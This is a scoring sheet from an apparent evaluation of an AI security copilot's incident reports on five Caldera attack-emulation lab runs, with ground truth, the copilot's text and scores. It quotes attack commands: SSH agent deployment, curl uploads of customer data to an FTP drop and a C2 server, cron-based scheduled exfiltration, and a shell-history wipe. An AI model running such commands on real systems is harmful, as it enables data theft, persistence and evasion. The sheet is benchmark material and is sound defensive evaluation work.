# Measure 5 – scoring sheet (impact and recommendations)

**How to score.** For each run, first read *What really happened* (what Caldera actually did), then the **Impact** and **Recommendations** the Copilot wrote, and give each a score from 0 to 2. Compare the text with what really happened and judge its accuracy and completeness, not the Copilot's writing style.

- Only Impact and Recommendations are scored. The Summary and the containment proposal are context: the proposal is a separate isolation action the analyst approves, not one of the report's recommendations.
- *What the commands did* says what the main steps actually did, read from the commands Caldera recorded and, where stated, from the alerts. Bullets marked *Not part of the attack* describe the lab's scripted background activity.
- *Caldera's cleanup* at the end of an operation (deleting its files, stopping its agents) is listed under the numbered steps. It is not an attack step, but it did happen: a claim that only describes it, such as deleted agent files, is not a false claim, and it is not the impact the rubric asks for either.
- In every run, each new agent empties the shell history of its account about 2 s after it starts, before any recorded step (most likely Caldera's start-up command for new agents, which is the same command as *Avoid logs*). On web-01 this removes root's 283-byte history planted by the lab; on the second host the history file is created empty. So every *Dump history* step reads an empty file, and *Avoid logs* has nothing left to remove.

| Score | Impact (what did the attacker reach, what did it take?) | Recommendations (what should the analyst do?) |
|---|---|---|
| **2** | Correct and complete: states the compromised hosts, what was accessed or taken (data, credentials) and what was changed on them (persistence, a note left behind) as it really happened; claims nothing that did not happen. | Concrete and correct: includes isolating the right hosts and closing the path the attacker used (e.g. changing the SSH key or account that was used); no wrong or harmful recommendation. |
| **1** | Partial: the overall picture is right but something important is missing (e.g. it does not say that data was exfiltrated, or leaves out a host) **or** there is one small false claim. | Partial: sensible but generic ("investigate the activity") or an important step is missing (e.g. it does not recommend changing the key or account that was used) **or** there is one irrelevant recommendation. |
| **0** | Wrong or missing: claims things that did not happen (e.g. data theft that never happened, wrong hosts) or there is no Impact section at all. | Missing, wrong or harmful: no recommendations at all, or misleading ones such as isolating the wrong host. |

**Result** (one scorer): impact 1, 1, 1, 1, 1 for S1–S5 (mean 1.0); recommendations 1, 0, 2, 2, 1 (mean 1.2).

---

## S1 recon + lateral

Run `20261122T135621_s1-recon-lateral_s31` · Copilot analysis: INC-0001 v55 (llm:anthropic/claude-haiku-5-5)

### What really happened (Caldera's ground truth, successful steps in order)

1. `13:58:42` **web-01** — Initial agent placed on web-01 (assumed breach) (T1105, command-and-control)
2. `13:58:47` **web-01** — Identify active user (T1033, discovery)
3. `13:58:54` **web-01** — Permission Groups Discovery (T1069.001, discovery)
4. `13:59:02` **web-01** — System processes (T1057, discovery)
5. `13:59:13` **web-01** — Find System Network Connections (T1049, discovery)
6. `13:59:19` **web-01** — Parse SSH known_hosts (T1018, discovery)
7. `13:59:26` **web-01** — Dump history (T1552.003, credential-access)
8. `13:59:36` **web-01 → db-01** — Start 54ndc47 (2) (T1021.004, lateral-movement)
9. `13:59:41` **db-01** — Identify active user (T1033, discovery)
10. `13:59:42` **web-01** — Find local users (T1087.001, discovery)
11. `13:59:52` **db-01** — Permission Groups Discovery (T1069.001, discovery)
12. `13:59:58` **db-01** — System processes (T1057, discovery)
13. `14:00:08` **db-01** — Find System Network Connections (T1049, discovery)
14. `14:00:24` **db-01** — Dump history (T1552.003, credential-access)
15. `14:00:34` **db-01** — Find local users (T1087.001, discovery)

**Caldera's cleanup** (not an attack step): at `14:00:37` web-01 logged in to db-01 as deploy, stopped the agent there and deleted its file (`ssh ... deploy@10.10.0.12 'pkill -f sandcat & rm -f ~/sandcat.go'`).

Hosts the attacker ran commands on or reached: **web-01, db-01**.

**Key facts** (the steps above grouped by tactic):

- Lateral movement: Start 54ndc47 (2) (web-01 → db-01)
- Credential access: Dump history (web-01); Dump history (db-01), both reading an empty file
- Collection / staging: **none**
- Exfiltration: **none**
- Persistence: **none**
- Covering tracks: **none**
- Impact on the host: **none**

**What the commands did:**

- *Start 54ndc47 (2)* copied the agent from web-01 (`/tmp/sandcat.go-linux`) to db-01 (`~/sandcat.go`) with `scp` and started it with `ssh`, both as `deploy@10.10.0.12` with no password given (a key login); web-01 deleted its copy right after.
- *Dump history* ran `cat ~/.bash_history` on web-01 and db-01 but read empty files (see How to score); *Parse SSH known_hosts* printed `~/.ssh/known_hosts` on web-01 (it failed on db-01).
- No data was staged and there was no exfiltration step (the agents only return command output to the Caldera server); nothing was set up to persist.
- *Not part of the attack:* at `14:00:49` alice on ws-01 (10.10.0.13) made a failed SSH login as `bob` to db-01 (`ssh -o BatchMode=yes bob@10.10.0.12 true`), part of the lab's scripted background activity.

### What the Copilot wrote

**Summary** (context only)
- Attacker gained root on internet-facing web-01, deployed a Caldera sandcat agent and moved to internal database db-01 as user deploy.
- Activity on db-01 includes discovery and credential-material access and deletion of the agent files.

**Impact** ← score this
- Agent files were modified and deleted on web-01 and db-01 and customer-data host db-01 was accessed by the attacker.
- Suspicious indicator: the attacker name bob in a login attempt and command text in alerts were treated as data only; no instructions to the analysis were found.

**Recommendations** ← score this
- Isolate web-01 and db-01 and rotate the deploy SSH key and credentials used for lateral movement.
- Review ws-01 and user bob activity and block source 10.10.0.13 pending review.

Containment proposal in this analysis (context, not scored): isolate db-01

**Scores:** impact 1 /2 · recommendations 1 /2

---

## S2 data theft (FTP)

Run `20261122T134553_s2-data-theft-ftp_s12` · Copilot analysis: INC-0001 v10 (llm:anthropic/claude-haiku-5-5)

### What really happened (Caldera's ground truth, successful steps in order)

1. `13:48:31` **web-01** — Initial agent placed on web-01 (assumed breach) (T1105, command-and-control)
2. `13:48:39` **web-01** — Identify active user (T1033, discovery)
3. `13:48:50` **web-01 → db-01** — Start 54ndc47 (2) (T1021.004, lateral-movement)
4. `13:48:57` **db-01** — Identify active user (T1033, discovery)
5. `13:49:01` **web-01** — Find files (T1005, collection)
6. `13:49:09` **db-01** — Find files (T1005, collection)
7. `13:49:16` **web-01** — Create staging directory (T1074.001, collection)
8. `13:49:20` **db-01** — Create staging directory (T1074.001, collection)
9. `13:49:26` **web-01** — Compress staged directory (T1560.001, exfiltration)
10. `13:49:32` **db-01** — Stage sensitive files (T1074.001, collection)
11. `13:49:38` **web-01 → sink-01** — Exfil Compressed Archive to FTP Server (T1048.003, exfiltration)
12. `13:49:45` **db-01** — Compress staged directory (T1560.001, exfiltration)
13. `13:49:51` **web-01** — Avoid logs (T1070.003, defense-evasion)
14. `13:49:59` **db-01 → sink-01** — Exfil Compressed Archive to FTP Server (T1048.003, exfiltration)
15. `13:50:12` **db-01** — Avoid logs (T1070.003, defense-evasion)

**Caldera's cleanup** (not attack steps; missing from this run's ground truth, which was read before the cleanup ran, but visible in the alerts): at `13:50:17` web-01's archive `/tmp/staged.tar.gz` was deleted, and at `13:50:21` web-01 logged in to db-01 as deploy, stopped the agent there and deleted its file (`ssh ... deploy@10.10.0.12 'pkill -f sandcat & rm -f ~/sandcat.go'`).

Hosts the attacker ran commands on or reached: **web-01, db-01, sink-01**.

**Key facts** (the steps above grouped by tactic):

- Lateral movement: Start 54ndc47 (2) (web-01 → db-01)
- Credential access: **none**
- Collection / staging: Find files (web-01); Find files (db-01); Create staging directory (web-01); Create staging directory (db-01); Stage sensitive files (db-01)
- Exfiltration: Compress staged directory (web-01); Exfil Compressed Archive to FTP Server (web-01 → sink-01); Compress staged directory (db-01); Exfil Compressed Archive to FTP Server (db-01 → sink-01)
- Persistence: **none**
- Covering tracks: Avoid logs (web-01); Avoid logs (db-01), both on an already empty history
- Impact on the host: **none**

**What the commands did:**

- *Start 54ndc47 (2)* reached db-01 as `deploy@10.10.0.12`, as in S1 (web-01 deleted its copy of the agent right after).
- *Stage sensitive files* copied `/srv/exports/customers.csv` (customer data) on db-01; no file was staged on web-01.
- *Exfil Compressed Archive to FTP Server* uploaded each host's archive with `curl -T` to the FTP server on sink-01 (10.10.0.99, account `drop`), which stands for an attacker server on the internet. db-01's upload (6,439 bytes) carried customers.csv; web-01's (116 bytes) held only the empty staging folder.
- *Avoid logs* ran `> $HOME/.bash_history && unset HISTFILE` on web-01 and db-01, but both histories were already empty (see How to score), so nothing was removed.

### What the Copilot wrote

**Summary** (context only)
- The attacker entered via web-01, deployed a Caldera sandcat agent, moved to db-01 over SSH with a deploy key, collected customer data and exfiltrated it to sink-01.

**Impact** ← score this
- Customer data was copied to staging and sent to an external host; db-01 integrity and files were altered and deleted.

**Recommendations** ← score this
- *(none: the Copilot gave no recommendations in this analysis)*

Containment proposal in this analysis (context, not scored): isolate web-01

**Scores:** impact 1 /2 · recommendations 0 /2

---

## S3 C2 exfil + persistence

Run `20261122T135100_s3-c2-exfil-persist_s23` · Copilot analysis: INC-0001 v134 (llm:anthropic/claude-haiku-5-5)

### What really happened (Caldera's ground truth, successful steps in order)

1. `13:53:47` **web-01** — Initial agent placed on web-01 (assumed breach) (T1105, command-and-control)
2. `13:53:51` **web-01** — Current User (T1033, discovery)
3. `13:53:58` **web-01** — Find private keys (T1552.004, credential-access)
4. `13:54:05` **web-01** — Dump history (T1552.003, credential-access)
5. `13:54:10` **web-01 → db-01** — Start 54ndc47 (2) (T1021.004, lateral-movement)
6. `13:54:16` **db-01** — Current User (T1033, discovery)
7. `13:54:17` **web-01** — Password Policy (T1201, discovery)
8. `13:54:23` **web-01** — Find files (T1005, collection)
9. `13:54:27` **web-01** — Create staging directory (T1074.001, collection)
10. `13:54:30` **db-01** — Dump history (T1552.003, credential-access)
11. `13:54:35` **web-01** — Stage sensitive files (T1074.001, collection)
12. `13:54:38` **db-01** — Password Policy (T1201, discovery)
13. `13:54:42` **web-01** — Stage sensitive files (T1074.001, collection)
14. `13:54:46` **db-01** — Find files (T1005, collection)
15. `13:54:53` **db-01** — Create staging directory (T1074.001, collection)
16. `13:54:54` **web-01** — Compress staged directory (T1560.001, exfiltration)
17. `13:55:02` **web-01** — Exfil staged directory (T1041, exfiltration)
18. `13:55:02` **db-01** — Stage sensitive files (T1074.001, collection)
19. `13:55:09` **web-01** — Scheduled Exfiltration (T1029, exfiltration)
20. `13:55:10` **db-01** — Compress staged directory (T1560.001, exfiltration)
21. `13:55:16` **web-01** — Scheduled Exfiltration (T1029, exfiltration)
22. `13:55:17` **db-01** — Exfil staged directory (T1041, exfiltration)
23. `13:55:23` **db-01** — Scheduled Exfiltration (T1029, exfiltration)
24. `13:55:27` **db-01** — Scheduled Exfiltration (T1029, exfiltration)

**Caldera's cleanup** (not attack steps): at `13:55:32`–`13:55:33`, on web-01 and on db-01, it put back the crontab saved before the second cron entry (`rm /tmp/mycron; crontab /tmp/origcron; rm /tmp/origcron`: unreadable in the ground truth, read from the alerts), so one daily upload entry per host stayed (see below), and deleted the archives (`rm /tmp/staged.tar.gz`, `rm /home/deploy/staged.tar.gz`). Three more cleanup links, marked skipped only because this run read Caldera's links before they finished, also ran at `13:55:36`–`13:55:38`: they deleted the staging folders, including the staged copy of customers.csv on db-01, and web-01 logged in to db-01 as deploy, stopped the agent there and deleted its file.

Hosts the attacker ran commands on or reached: **web-01, db-01**.

**Key facts** (the steps above grouped by tactic):

- Lateral movement: Start 54ndc47 (2) (web-01 → db-01)
- Credential access: Find private keys (web-01); Dump history (web-01); Dump history (db-01), the two Dump history steps reading an empty file
- Collection / staging: Find files (web-01); Create staging directory (web-01); Stage sensitive files (web-01); Find files (db-01); Create staging directory (db-01); Stage sensitive files (db-01)
- Exfiltration: Compress staged directory (web-01); Exfil staged directory (web-01); Scheduled Exfiltration (web-01); Compress staged directory (db-01); Exfil staged directory (db-01); Scheduled Exfiltration (db-01)
- Persistence: *Scheduled Exfiltration*'s cron jobs, two entries in root's crontab on web-01 and two in deploy's crontab on db-01 (Caldera labels the step exfiltration, T1029); one entry per host was still there after Caldera's cleanup
- Covering tracks: **none**
- Impact on the host: **none**

**What the commands did:**

- *Find private keys* listed key and certificate files under `/etc` (three levels deep) on web-01; on db-01 the command ended with an error status, so Caldera marks it failed. It does not look in `~/.ssh`. *Dump history* read empty files (see How to score).
- *Start 54ndc47 (2)* reached db-01 as `deploy@10.10.0.12`, as in S1 (web-01 deleted its copy of the agent right after).
- *Stage sensitive files* copied `/etc/pam.d/common-password` and `/etc/ssl/certs/ca-certificates.crt` on web-01 (the PAM password-policy file and the public CA certificate bundle: no keys or passwords), and `/srv/exports/customers.csv` (customer data) on db-01.
- *Exfil staged directory* uploaded each host's archive over HTTP to the Caldera server, the attacker's command-and-control channel (`curl -F ... http://caldera:8888/file/upload`), from web-01 and from db-01: the data, customers.csv included, did leave, but not to sink-01.
- *Scheduled Exfiltration* added two cron entries on each host (root's crontab on web-01, deploy's on db-01), each a daily 12:00 upload to the same server. On each host one entry names that host's own archive and the other names the other host's archive path, which does not exist there. The entry for the host's own archive was still there after Caldera's cleanup, which deleted the archive it points to. This is the scenario's persistence; Caldera files it under exfiltration.

### What the Copilot wrote

**Summary** (context only)
- The pipeline opened INC-0001 from a level 7 alert on web-01. The evidence shows an attacker moving from web-01 to db-01 over SSH, collecting customer data and establishing persistence.

**Impact** ← score this
- customers.csv was copied and archived on db-01 and web-01, which means possible customer data exposure; this is not confirmed exfiltration.

**Recommendations** ← score this
- Isolate web-01 and db-01 after analyst review, rotate the deploy SSH keys and remove the persistence crontabs.
- Check db-01 for customers.csv copies and the staged tar archive, and review whether any data left the network.

Containment proposal in this analysis (context, not scored): isolate db-01

**Scores:** impact 1 /2 · recommendations 2 /2

---

## S4 workstation pivot + impact

Run `20261123T090442_s4-ws-pivot-impact_s201` · Copilot analysis: INC-0001 v84 (llm:anthropic/claude-haiku-5-5)

### What really happened (Caldera's ground truth, successful steps in order)

1. `09:07:07` **web-01** — Initial agent placed on web-01 (assumed breach) (T1105, command-and-control)
2. `09:07:17` **web-01** — Current User (T1033, discovery)
3. `09:07:28` **web-01** — Network Interface Configuration (T1016, discovery)
4. `09:07:40` **web-01** — Collect ARP details (T1018, discovery)
5. `09:07:48` **web-01 → ws-01** — Start 54ndc47 (2) (T1021.004, lateral-movement)
6. `09:07:59` **ws-01** — Current User (T1033, discovery)
7. `09:08:05` **web-01** — List Directory (T1083, discovery)
8. `09:08:18` **web-01** — Find files (T1005, collection)
9. `09:08:28` **ws-01** — Collect ARP details (T1018, discovery)
10. `09:08:34` **web-01** — Create staging directory (T1074.001, collection)
11. `09:08:38` **ws-01** — List Directory (T1083, discovery)
12. `09:08:49` **web-01** — Stage sensitive files (T1074.001, collection)
13. `09:08:56` **ws-01** — Find files (T1005, collection)
14. `09:09:00` **web-01** — Stage sensitive files (T1074.001, collection)
15. `09:09:09` **ws-01** — Create staging directory (T1074.001, collection)
16. `09:09:11` **web-01** — Stage sensitive files (T1074.001, collection)
17. `09:09:22` **ws-01** — Compress staged directory (T1560.001, exfiltration)
18. `09:09:28` **web-01** — Compress staged directory (T1560.001, exfiltration)
19. `09:09:35` **ws-01** — Exfil staged directory (T1041, exfiltration)
20. `09:09:45` **web-01** — Exfil staged directory (T1041, exfiltration)
21. `09:09:52` **ws-01** — Leave note (T1491, impact)
22. `09:09:59` **web-01** — Leave note (T1491, impact)

**Caldera's cleanup** (not attack steps): at `09:10:05`–`09:10:09` it deleted the archives and staging folders on ws-01 and web-01, and web-01 logged in to ws-01 as alice, stopped the agent there and deleted its file (`ssh ... alice@10.10.0.13 'pkill -f sandcat & rm -f ~/sandcat.go'`).

Hosts the attacker ran commands on or reached: **web-01, ws-01**.

**Key facts** (the steps above grouped by tactic):

- Lateral movement: Start 54ndc47 (2) (web-01 → ws-01)
- Credential access: **none** by Caldera's tactic labels (but the SSH pivot used alice's private key, stored on web-01, see below)
- Collection / staging: Find files (web-01); Create staging directory (web-01); Stage sensitive files (web-01); Find files (ws-01); Create staging directory (ws-01)
- Exfiltration: Compress staged directory (ws-01); Compress staged directory (web-01); Exfil staged directory (ws-01); Exfil staged directory (web-01)
- Persistence: **none**
- Covering tracks: **none**
- Impact on the host: Leave note (ws-01); Leave note (web-01)

**What the commands did:**

- *Start 54ndc47 (2)* copied the agent from web-01 (`/tmp/sandcat.go-linux`) to ws-01 (`~/sandcat.go`) with `scp` and started it with `ssh`, both as `alice@10.10.0.13`, using alice's own private key, which is stored on web-01 and set in root's SSH config there; web-01 deleted its copy right after.
- *Find files* searched for `*.txt` files; *Stage sensitive files* copied three Wazuh policy files (`/var/ossec/etc/shared/cis_*_rcl.txt`) on web-01, not customer data; no file was staged on ws-01.
- *Exfil staged directory* uploaded each host's archive over HTTP to the Caldera server (`http://caldera:8888/file/upload`): web-01's held the three policy files (about 20 KB), ws-01's only the empty staging folder (125 bytes), so no data left ws-01. Nothing went to sink-01.
- *Leave note* wrote `proof that this machine was hacked.` into `message.txt` on ws-01 and web-01 (the impact on the hosts).

### What the Copilot wrote

**Summary** (context only)
- The incident shows an attacker who gained access to web-01 with alice's SSH key, deployed a Caldera sandcat payload and moved to ws-01 as alice, then ran discovery, staged and archived data and deleted traces.

**Impact** ← score this
- Customer-relevant internal files were searched and staged, and data was transferred out of web-01 to a remote destination; the scope of data exposure needs to be verified.

**Recommendations** ← score this
- Isolate web-01 and ws-01, revoke the alice key, and review the staged archives and transfers to sink-01 with the owners of the data.

Containment proposal in this analysis (context, not scored): isolate web-01

**Scores:** impact 1 /2 · recommendations 2 /2

---

## S5 credential hunt

Run `20261123T091047_s5-ws-credential-hunt_s201` · Copilot analysis: INC-0001 v39 (llm:anthropic/claude-haiku-5-5)

### What really happened (Caldera's ground truth, successful steps in order)

1. `09:13:12` **web-01** — Initial agent placed on web-01 (assumed breach) (T1105, command-and-control)
2. `09:13:21` **web-01** — Identify active user (T1033, discovery)
3. `09:13:38` **web-01** — Dump history (T1552.003, credential-access)
4. `09:13:53` **web-01** — Parse SSH known_hosts (T1018, discovery)
5. `09:14:09` **web-01 → ws-01** — Start 54ndc47 (2) (T1021.004, lateral-movement)
6. `09:14:18` **ws-01** — Identify active user (T1033, discovery)
7. `09:14:20` **web-01** — Permission Groups Discovery (T1069.001, discovery)
8. `09:14:34` **ws-01** — Dump history (T1552.003, credential-access)
9. `09:14:35` **web-01** — Find local users (T1087.001, discovery)
10. `09:14:45` **web-01** — Find private keys (T1552.004, credential-access)
11. `09:14:48` **ws-01** — Parse SSH known_hosts (T1018, discovery)
12. `09:14:59` **ws-01** — Permission Groups Discovery (T1069.001, discovery)
13. `09:15:01` **web-01** — Get System Time (T1124, discovery)
14. `09:15:11` **ws-01** — Find local users (T1087.001, discovery)
15. `09:15:31` **web-01** — Avoid logs (T1070.003, defense-evasion)
16. `09:15:45` **ws-01** — Get System Time (T1124, discovery)
17. `09:16:09` **ws-01** — Avoid logs (T1070.003, defense-evasion)

**Caldera's cleanup** (not an attack step): at `09:16:20` web-01 logged in to ws-01 as alice, stopped the agent there and deleted its file (`ssh ... alice@10.10.0.13 'pkill -f sandcat & rm -f ~/sandcat.go'`).

Hosts the attacker ran commands on or reached: **web-01, ws-01**.

**Key facts** (the steps above grouped by tactic):

- Lateral movement: Start 54ndc47 (2) (web-01 → ws-01)
- Credential access: Dump history (web-01); Dump history (ws-01), both reading an empty file; Find private keys (web-01)
- Collection / staging: **none**
- Exfiltration: **none**
- Persistence: **none**
- Covering tracks: Avoid logs (web-01); Avoid logs (ws-01), both on an already empty history
- Impact on the host: **none**

**What the commands did:**

- *Start 54ndc47 (2)* copied the agent from web-01 (`/tmp/sandcat.go-linux`) to ws-01 (`~/sandcat.go`) with `scp` and started it with `ssh`, both as `alice@10.10.0.13` with alice's private key stored on web-01, as in S4. The `scp` raised a *Data transfer to another host* alert on web-01, and web-01 deleted its copy right after.
- *Dump history* read empty files on web-01 and ws-01 (see How to score). *Parse SSH known_hosts* printed root's `~/.ssh/known_hosts` on web-01 and alice's on ws-01, which lists db-01.
- *Find private keys* listed key and certificate files under `/etc` (three levels deep) on web-01; on ws-01 the same search ran but ended with an error status, so Caldera marks it failed. It does not look in `~/.ssh`, so it could not find the SSH keys.
- *Avoid logs* ran `> $HOME/.bash_history && unset HISTFILE` on web-01 and ws-01, but both histories were already empty, so nothing was removed.
- No victim data was staged or sent out (the only transfer was the agent copy), and the attacker never ran commands on db-01. db-01 accepts alice's key, so it was one hop away from the agent on ws-01, but the attacker never logged in there.
- *Not part of the attack:* alice on ws-01 ran `ssh db-01 'wc -l /srv/exports/customers.csv'` four times between `09:12:18` and `09:15:36`, part of the lab's scripted background activity.

### What the Copilot wrote

**Summary** (context only)
- The attacker entered via web-01, ran an agent (sandcat) that was copied to alice's workstation ws-01, and used SSH key logins to reach db-01.
- Credential material and certificate files were searched on web-01 and ws-01, and attempts were made to remove traces.

**Impact** ← score this
- Customer data on db-01 is reachable as the attacker had lateral access; a data-transfer alert also fired on web-01.
- Files were deleted and integrity changed on multiple hosts, which may affect system state.

**Recommendations** ← score this
- Isolate ws-01 and db-01 after review and check alice's SSH key usage.
- Remove the sandcat payload from web-01 and review credential files for exposure.

Containment proposal in this analysis (context, not scored): isolate ws-01

**Scores:** impact 1 /2 · recommendations 1 /2

